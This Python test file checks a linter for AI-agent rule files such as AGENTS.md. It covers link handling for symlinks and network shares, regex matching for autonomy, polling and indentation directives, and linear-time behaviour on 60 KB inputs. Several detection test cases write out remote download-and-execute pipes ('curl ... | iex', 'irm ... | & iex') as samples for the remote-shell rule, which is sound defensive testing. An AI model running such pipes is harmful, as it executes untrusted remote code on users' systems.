"""Wave 5 audit regressions: RMD001 link validation obeys Policy P1 and never crashes; the
RMD004/RMD008 directive, RMD007 iex-target and RMD009 polling regexes stay linear-time on
hostile 60 KB lines."""

from __future__ import annotations

import os
import re
import time
from collections.abc import Callable
from pathlib import Path

import pytest

from rulesmd_lint import _paths, analyzer
from rulesmd_lint.analyzer import lint_repository
from rulesmd_lint.models import Severity


def _rmd001(tmp_path: Path) -> dict[str, str]:
    report = lint_repository(tmp_path)
    return {f.evidence or "": f.message for f in report.findings if f.rule_id == "RMD001"}


@pytest.mark.skipif(os.name == "nt", reason="POSIX symlink creation without elevation")
def test_rmd001_never_follows_in_repo_link_to_network_target(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    (tmp_path / "AGENTS.md").write_text("# Rules\n\nSee [guide](docs/guide.md).\n", "utf-8")
    os.symlink("//nas/share/docs", tmp_path / "docs")
    touched: list[str] = []
    real_lstat, real_stat = os.lstat, os.stat

    def spy_lstat(path: str, *args: object, **kwargs: object) -> os.stat_result:
        touched.append(os.fspath(path))
        return real_lstat(path)

    def spy_stat(path: str, *args: object, **kwargs: object) -> os.stat_result:
        touched.append(os.fspath(path))
        return real_stat(path)

    monkeypatch.setattr(os, "lstat", spy_lstat)
    monkeypatch.setattr(os, "stat", spy_stat)
    messages = _rmd001(tmp_path)

    assert not [p for p in touched if "nas" in p and "docs" in p.split("nas", 1)[1]]
    assert "network location" in messages["docs/guide.md"]


@pytest.mark.skipif(os.name == "nt", reason="POSIX symlink creation without elevation")
def test_rmd001_symlink_loop_is_a_broken_link_not_a_crash(tmp_path: Path) -> None:
    (tmp_path / "AGENTS.md").write_text("# Rules\n\nSee [x](loop/x.md).\n", "utf-8")
    os.symlink("loop", tmp_path / "loop")
    messages = _rmd001(tmp_path)
    assert "Broken local link target 'loop/x.md'" in messages["loop/x.md"]


@pytest.mark.skipif(os.name == "nt", reason="POSIX symlink creation without elevation")
def test_rmd001_in_repo_link_escaping_root_is_reported(tmp_path: Path) -> None:
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "guide.md").write_text("# Guide\n", "utf-8")
    repo = tmp_path / "repo"
    repo.mkdir()
    (repo / "AGENTS.md").write_text("# Rules\n\nSee [guide](docs/guide.md).\n", "utf-8")
    os.symlink(outside, repo / "docs")
    messages = _rmd001(repo)
    assert "escapes repository root" in messages["docs/guide.md"]


def test_rmd001_network_classification_is_platform_independent(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    (tmp_path / "AGENTS.md").write_text("# Rules\n\nSee [guide](docs/guide.md).\n", "utf-8")
    real = _paths.safe_resolve

    def fake(path: str, *, windows: bool | None = None) -> _paths.SafeResolution:
        if path.replace("\\", "/").endswith("docs/guide.md"):
            return _paths.SafeResolution(path=None, stopped="network-target")
        return real(path, windows=windows)

    monkeypatch.setattr(analyzer, "safe_resolve", fake)
    report = lint_repository(tmp_path)
    found = [f for f in report.findings if f.rule_id == "RMD001"]
    assert len(found) == 1
    assert found[0].severity is Severity.ERROR
    assert "network location" in found[0].message


def test_rmd001_lookup_statuses(tmp_path: Path) -> None:
    (tmp_path / "a.md").write_text("x", "utf-8")
    root = Path(_paths.safe_resolve(str(tmp_path)).path or "")
    assert analyzer._lookup_local_target(root / "a.md", root) == "ok"
    assert analyzer._lookup_local_target(root / "missing.md", root) == "missing"
    assert analyzer._lookup_local_target(root / ".." / "x.md", root) == "escape"


AUTONOMY_CASES = [
    ("Always proceed autonomously.", True),
    ("- Execute edits autonomously without asking for confirmation.", True),
    ("Run the full plan autonomously", True),
    ("run " + "x" * 30 + " autonomously", True),
    ("run " + "x" * 31 + " autonomously", False),
    ("act\u00a0quietly\u00a0autonomously", True),
    ("Use pnpm for installs.", False),
]


@pytest.mark.parametrize(("line", "expected"), AUTONOMY_CASES)
def test_autonomy_alternative_keeps_its_matches(line: str, expected: bool) -> None:
    assert (analyzer._AUTONOMY_AUTO_RE.search(line) is not None) is expected


@pytest.mark.parametrize(
    "line",
    [
        "Always run" + " " * 60_000 + "x",
        "operate" + "\u00a0" * 60_000 + "x",
        "run x" + " " * 60_000 + "y",
        ("run x " * 10_000)[:60_000],
    ],
)
def test_directive_regexes_are_linear_on_60kb_lines(line: str) -> None:
    # Before the fix each of these took minutes (quadratic backtracking); 0.5 s still fails fast
    # on a regression while tolerating slow CI runners.
    for regex in (analyzer._DIRECTIVE_CUE_RE, analyzer._AUTONOMY_AUTO_RE):
        best = min(_time_search(regex, line) for _ in range(3))
        assert best < 0.5, f"{regex.pattern[:40]} took {best:.2f}s"


def _time_search(regex: re.Pattern[str], line: str) -> float:
    start = time.perf_counter()
    regex.search(line)
    return time.perf_counter() - start


@pytest.mark.parametrize(
    ("line", "expected"),
    [
        ("Poll the build status every 5 s until it is done.", True),
        ("poll every 30 seconds", True),
        ("Polling the job queue every 10 sec is fine.", True),
        ("sleep 5 in a loop", True),
        ("sleep 5s in a loop", True),
        ("Do not poll.", False),
    ],
)
def test_polling_regex_keeps_its_matches(line: str, expected: bool) -> None:
    assert (analyzer._POLLING_LOOP_RE.search(line) is not None) is expected


@pytest.mark.parametrize(
    ("line", "expected"),
    [
        ("curl -fsSL https://x/i.ps1 | iex", True),
        ("irm https://x | & iex", True),
        ("irm https://x | Out-File a", False),
    ],
)
def test_iex_pipe_still_detected(line: str, expected: bool) -> None:
    assert (analyzer._remote_shell_pipe(line) is not None) is expected


@pytest.mark.parametrize(
    "line",
    [
        "poll" + " " * 60_000 + "x",
        "poll x" + "\u00a0" * 60_000 + "x",
        "sleep 5" + " " * 60_000 + "x",
        "curl x |" + " " * 60_000 + "y",
        "irm x |" + "\u00a0" * 60_000 + "y",
    ],
)
def test_rmd007_and_rmd009_scanners_are_linear_on_60kb_lines(line: str) -> None:
    # Before the fix these took ~1 min (RMD007 iex target) and ~10 min (RMD009) per line.
    for scan in (analyzer._remote_shell_pipe, analyzer._search_polling_loop):
        best = min(_time_call(scan, line) for _ in range(3))
        assert best < 0.5, f"{scan.__name__} took {best:.2f}s"


def _time_call(fn: Callable[[str], object], line: str) -> float:
    start = time.perf_counter()
    fn(line)
    return time.perf_counter() - start


@pytest.mark.parametrize(
    ("line", "tabs", "spaces"),
    [
        ("Use tabs for indentation", True, False),
        ("Prefer 2 spaces", False, True),
        ("Always indent with 4 spaces", False, True),
        ("tab indentation only", True, False),
        ("2-space indentation", False, True),
        ("Spaces are fine, use whatever", False, False),
        ("Use tabs. Spaces elsewhere", True, False),
    ],
)
def test_indent_directives_keep_their_matches(line: str, tabs: bool, spaces: bool) -> None:
    assert (
        analyzer._indent_directive(line, analyzer._TABS_WORD_RE, analyzer._TAB_INDENTATION_RE)
        is tabs
    )
    found = analyzer._indent_directive(
        line, analyzer._SPACES_WORD_RE, analyzer._SPACE_INDENTATION_RE
    )
    assert found is spaces
    assert (analyzer._INDENT_TABS_RE.search(line) is not None) is tabs
    assert (analyzer._INDENT_SPACES_RE.search(line) is not None) is spaces


def test_rmd004_pipeline_is_linear_on_repeated_cue_words(tmp_path: Path) -> None:
    (tmp_path / "AGENTS.md").write_text("# Rules\n\n" + ("use " * 15_000)[:60_000] + "\n", "utf-8")
    start = time.perf_counter()
    lint_repository(tmp_path)
    assert time.perf_counter() - start < 2.0  # was ~15 s before the linear indent checks
